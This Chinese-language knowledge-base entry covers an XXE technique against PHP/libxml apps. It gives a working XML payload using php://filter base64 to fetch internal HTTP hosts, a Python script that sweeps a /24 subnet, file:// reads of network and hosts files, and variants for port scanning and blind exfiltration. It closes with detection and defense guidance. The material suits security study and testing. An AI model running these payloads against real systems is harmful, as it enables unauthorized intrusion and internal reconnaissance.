---
id: web-generic-xxe-php-filter-base64-intranet-host-discovery
title: XXE 外部实体 + php://filter base64 编码内网 HTTP 响应：遍历网段探测存活主机并回显 HTTP 内容
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-php-filter-base64-intranet-host-discovery
tags:
- xxe
- ssrf
- php
- php-filter
- intranet
- host-discovery
- recon
- external-entity
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1398
  verified_at: '2026-12-19T23:14:56+08:00'
  notes: 已对照原文实验三及 img/12 核对：php://filter/convert.base64-encode/resource=http://10.0.0.<i>/ 遍历探测脚本、先 file:// 读网络配置确定网段、10.0.0.3/.4/.5 返回可解码 Base64 回显均与原文一致；与既有 web-generic-xxe-php-filter-ssrf-internal-lfi-chain 为同 sink 但场景不同（网段主机发现 vs 双 Base64 LFI 读 flag），视为相邻不同链保留；原文未给受影响版本。
url: /docs/web/generic/xxe/web-generic-xxe-php-filter-base64-intranet-host-discovery/
draft: false
kb_aliases:
- XXE 内网主机探测
- php://filter resource=http 主机扫描
- XXE 存活主机发现
- XXE SSRF 网段探测
- php://filter 编码内网响应
---

## 一句话结论

在 PHP/libxml 且有回显的 XXE 点上，把外部实体写成 `php://filter/convert.base64-encode/resource=http://<IP>/`：解析器会替应用向内网 IP 发起 HTTP 请求，并把响应体先 Base64 编码再作为实体值回显；用脚本或 Burp Intruder 把 IP 从 1 遍历到 254，凡返回可解码 Base64 的 IP 就是存活的 Web 主机（解码还能看到页面内容/服务指纹），空响应或报错即不可达——先用 `file://` 读 `/etc/network/interfaces`、`/proc/net/arp`、`/etc/hosts` 拿到内网网段后，即可对整段做存活主机发现。

## 原理

- **XXE 即 SSRF**：`<!ENTITY xxe SYSTEM "URI">` 的 URI 由 XML 解析器按 URL/流语义读取。PHP 的 libxml 支持 `php://filter` 流包装器，`resource=` 后可以再写一个 URL（`http://...`），于是解析器先通过 HTTP 流执行一次请求，再由 filter 对响应做编码。
- **为什么用 convert.base64-encode**：内网 HTTP 响应多为 HTML/文本，含 `<`、`>`、`&` 等 XML 特殊字符；直接 `${响应}` 展开进 XML 文档会让实体值破坏文档结构、解析器报错。Base64 之后实体值是纯 `[A-Za-z0-9+/=]`，可以安全回显，攻击者解码即可还原原始响应。
- **存活判定**：目标 IP 有 HTTP 服务 → 返回一段 Base64 文本；IP 不存在/端口关闭 → HTTP 流打开失败，实体加载报错或响应为空。因此“响应里是否出现可解码的 Base64”就能区分存活主机（原文截图里 10.0.0.3、10.0.0.4、10.0.0.5 均返回了 Base64 内容）。
- **网段定位**：读 `file:///etc/network/interfaces`、`file:///proc/net/arp`、`file:///etc/hosts` 等，确定内网网段与相邻主机，避免盲扫。
- **为什么用 $ENTITY 而不是其它 SSRF 入口**：这个接口本来就解析 XML，实体解析发生在业务逻辑之前，攻击者无需登录或找到其它 SSRF 点；解析器进程通常能访问内网任意地址。
- **边界**：要求外部实体开启（或显式 `LIBXML_NOENT`）、启用 `php://filter` 且 `allow_url_fopen` 允许 HTTP 流、解析结果/错误能回显；无回显时可改用外部 DTD 把响应拼进 URL 做 OOB，但多行内容和特殊字符会受限。

## 触发条件

- PHP 应用存在 XXE 注入点且解析器允许外部实体（未调用 `libxml_disable_entity_loader(true)` / 未传安全选项），或旧版本 libxml 默认允许。
- 实体内容能回显（业务把解析出的字段输出）到响应，或错误信息里能带出实体/响应内容。
- `php://filter` 与 `http://` 流包装器可用（`allow_url_fopen=On`，默认常开）。
- 解析器所在主机可访问内网目标网段。

## 利用步骤

1. 用 `file:///etc/network/interfaces`、`file:///proc/net/arp`、`file:///etc/hosts` 读取网络配置，确定内网网段（如 10.0.0.0/24）。
2. 构造 XML：`<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=http://10.0.0.1/">`，并在文档中引用 `&xxe;`。
3. 写脚本遍历 IP（1–254），或把 IP 段放入 Burp Intruder 的 payload 位置逐个发包；对每个响应取回显中的 Base64。
4. 过滤报错/空响应，对非空 Base64 解码，查看标题、Server 头、页面内容，确认服务类型与命中主机。
5. 对存活主机进一步用 `http://IP:port` 做端口探测（响应差异 / Connection refused），或直接请求管理接口、再结合其它漏洞利用。

## PoC

单个 IP 的 XML（PHP 回显 XXE）：

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY>
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=http://10.0.0.3/">
]>
<xml><stuff>&xxe;</stuff></xml>
```

遍历 /24 的最小脚本片段（把实体 URI 拼进上面 XML 后 POST 为 `application/xml`，取响应中的 Base64 解码）：

```python
import base64, re, requests

def build_xml(uri):
    return f'''<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "{uri}">]>
<xml><stuff>&xxe;</stuff></xml>'''

for i in range(1, 255):
    ip = f"10.0.0.{i}"
    uri = f"php://filter/convert.base64-encode/resource=http://{ip}/"
    body = requests.post(TARGET, data=build_xml(uri).encode(), headers={"Content-Type": "application/xml"}, timeout=5).content
    # 从回显中按 Base64 形态提取并解码；解码成功且有内容即认为主机存活
```

```text
# 截图中的真实回显形态：10.0.0.3 / 10.0.0.4 / 10.0.0.5 返回 Base64，
# 其余 IP 为空或报错；base64.b64decode 后即内网页面内容
```

## 变体与关联

- **端口遍历**：同一手法把 URI 换成 `php://filter/convert.base64-encode/resource=http://<ip>:<port>/`，端口作为 Intruder 的 payload 位置；或直接把 `http://ip:port` 放进实体，按 `Connection refused` 与响应差异判断开放端口，见 [[web-generic-xxe-external-entity-internal-port-scan]]。
- **内网 LFI 链**：`php://filter/.../resource=http://内网/index.php?file=...` 可以继续打内网 LFI，见 [[web-generic-xxe-php-filter-ssrf-internal-lfi-chain]]。
- **盲外带**：无回显时用外部 DTD + 参数实体把响应拼进攻击者 URL；注意响应含换行/特殊字符时需编码或改 FTP 通道。
- **非 PHP 目标**：可直接用 `http://ip/` 实体并看错误/回显；Java 可用 `netdoc:`/`file:` 读本地网络配置。
- 基础与对照：[[web-generic-xxe-inband-file-read-default-insecure]]、[[web-generic-xxe-oob-exfil]]。

## 检测与防御

- **修复**：禁用外部实体与 DTD（`libxml_disable_entity_loader(true)`、`LIBXML_NONET`、不传 `LIBXML_NOENT`）；如必须解析 XML 使用默认安全解析器。
- **流包装器**：生产环境关闭 `allow_url_fopen` 或禁止 XML 解析上下文访问网络；WAF 拦截 XML 中的 `php://filter`、`resource=http`。
- **检测**：XML 请求体出现 `php://filter/convert.base64-encode/resource=http://` 与内网 IP/端口；响应体出现大段 Base64 文本；同一来源短时间内向多个内网 IP 发起 HTTP 请求（Web 服务器日志/防火墙）。
- **网络**：内网分段与出站 ACL，Web 服务器只允许访问必要后端；关闭不必要的内网管理服务；错误信息统一脱敏不回显。
